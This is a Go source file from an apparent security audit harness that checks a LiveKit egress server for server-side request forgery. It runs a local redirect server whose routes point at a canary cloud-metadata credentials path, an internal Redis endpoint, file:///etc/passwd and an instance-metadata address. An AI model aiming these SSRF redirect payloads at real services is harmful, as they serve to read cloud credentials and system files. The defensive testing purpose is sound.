package chaos

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"strings"
	"sync"
	"time"

	"github.com/livekit/protocol/livekit"
	lksdk "github.com/livekit/server-sdk-go/v2"

	"lk-apocalypse/internal/report"
)

type EgressSSRFConfig struct {
	HTTPURL          string
	APIKey           string
	APISecret        string
	CanaryAdminURL   string
	CanaryInternal   string
	RedirectHostAddr string
}

func RunEgressSSRFAudit(ctx context.Context, cfg EgressSSRFConfig) []report.Finding {
	if cfg.HTTPURL == "" {
		cfg.HTTPURL = "http://127.0.0.1:7880"
	}
	if cfg.APIKey == "" {
		cfg.APIKey = "devkey"
	}
	if cfg.APISecret == "" {
		cfg.APISecret = "secret"
	}
	if cfg.CanaryAdminURL == "" {
		cfg.CanaryAdminURL = "http://127.0.0.1:18080"
	}
	if cfg.CanaryInternal == "" {
		cfg.CanaryInternal = "http://canary-metadata:8080/latest/meta-data/iam/security-credentials/prod-role"
	}
	if cfg.RedirectHostAddr == "" {
		cfg.RedirectHostAddr = "172.17.0.1:18081"
	}

	fmt.Printf("🕵️  [EGRESS-SSRF] Launching Headless Chrome Sandbox Escape & Redirect Chain Probes...\n")

	nonceBytes := make([]byte, 6)
	_, _ = rand.Read(nonceBytes)
	token := "CANARY_" + hex.EncodeToString(nonceBytes)

	var mu sync.Mutex
	var hitVectors []string

	mux := http.NewServeMux()
	mux.HandleFunc("/hop-metadata", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, cfg.CanaryInternal+"?leak="+token, http.StatusFound)
	})
	mux.HandleFunc("/hop-redis", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "http://toxiproxy:16381/INFO", http.StatusTemporaryRedirect)
	})
	mux.HandleFunc("/hop-file", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "file:///etc/passwd", http.StatusFound)
	})
	mux.HandleFunc("/hop-imds", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "http://169.254.169", http.StatusFound)
	})

	trapSrv := &http.Server{
		Addr:    ":18081",
		Handler: mux,
	}
	go func() {
		_ = trapSrv.ListenAndServe()
	}()
	defer func() {
		shutdownCtx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer cancel()
		_ = trapSrv.Shutdown(shutdownCtx)
	}()

	egressClient := lksdk.NewEgressClient(cfg.HTTPURL, cfg.APIKey, cfg.APISecret)

	vectors := []struct {
		name string
		url  string
	}{
		{"DirectInternalCanary", cfg.CanaryInternal + "?direct=" + token},
		{"HTTP302RedirectToMetadata", fmt.Sprintf("http://%s/hop-metadata", cfg.RedirectHostAddr)},
		{"HTTP307RedirectToInternalRedis", fmt.Sprintf("http://%s/hop-redis", cfg.RedirectHostAddr)},
		{"HTTP302RedirectToLocalFile", fmt.Sprintf("http://%s/hop-file", cfg.RedirectHostAddr)},
		{"CloudIMDSv1Probe", fmt.Sprintf("http://%s/hop-imds", cfg.RedirectHostAddr)},
	}

	for _, v := range vectors {
		reqCtx, cancel := context.WithTimeout(ctx, 5*time.Second)
		info, err := egressClient.StartWebEgress(reqCtx, &livekit.WebEgressRequest{
			Url: v.url,
			FileOutputs: []*livekit.EncodedFileOutput{
				{
					Filepath: fmt.Sprintf("/tmp/ssrf-%s-%s.mp4", v.name, token),
				},
			},
		})
		cancel()
		if err == nil && info != nil {
			mu.Lock()
			hitVectors = append(hitVectors, fmt.Sprintf("Accepted WebEgress job (%s) for vector %s -> %s", info.EgressId, v.name, v.url))
			mu.Unlock()
			stopCtx, stopCancel := context.WithTimeout(context.Background(), 2*time.Second)
			_, _ = egressClient.StopEgress(stopCtx, &livekit.StopEgressRequest{EgressId: info.EgressId})
			stopCancel()
		}
	}

	time.Sleep(3 * time.Second)

	var findings []report.Finding
	if canaryHits := pollCanaryHits(cfg.CanaryAdminURL, token); canaryHits != "" {
		summary := fmt.Sprintf("CRITICAL SSRF SANDBOX ESCAPE: livekit-egress reached internal metadata canary (%s)", canaryHits)
		fmt.Printf("   🚨 [CRITICAL] %s\n", summary)
		findings = append(findings, report.Finding{
			Kind:       report.KindSSRFEscape,
			Repo:       "livekit-egress",
			Package:    cfg.HTTPURL,
			Test:       "EgressSSRFSandboxEscapeOracle",
			Summary:    summary,
			StackTrace: fmt.Sprintf("CanaryToken=%s\nCanaryLogs:\n%s\nAcceptedJobs:\n%s", token, canaryHits, strings.Join(hitVectors, "\n")),
		})
	} else {
		fmt.Printf("   ✅ [EGRESS-SSRF] Zero internal metadata hits across %d SSRF vectors (accepted jobs: %d)\n", len(vectors), len(hitVectors))
	}

	return findings
}

func pollCanaryHits(adminURL, token string) string {
	client := &http.Client{Timeout: 2 * time.Second}
	resp, err := client.Get(adminURL + "/hits")
	if err != nil {
		return ""
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	logs := string(body)
	if strings.Contains(logs, token) || strings.Contains(logs, "meta-data") {
		return logs
	}
	return ""
}
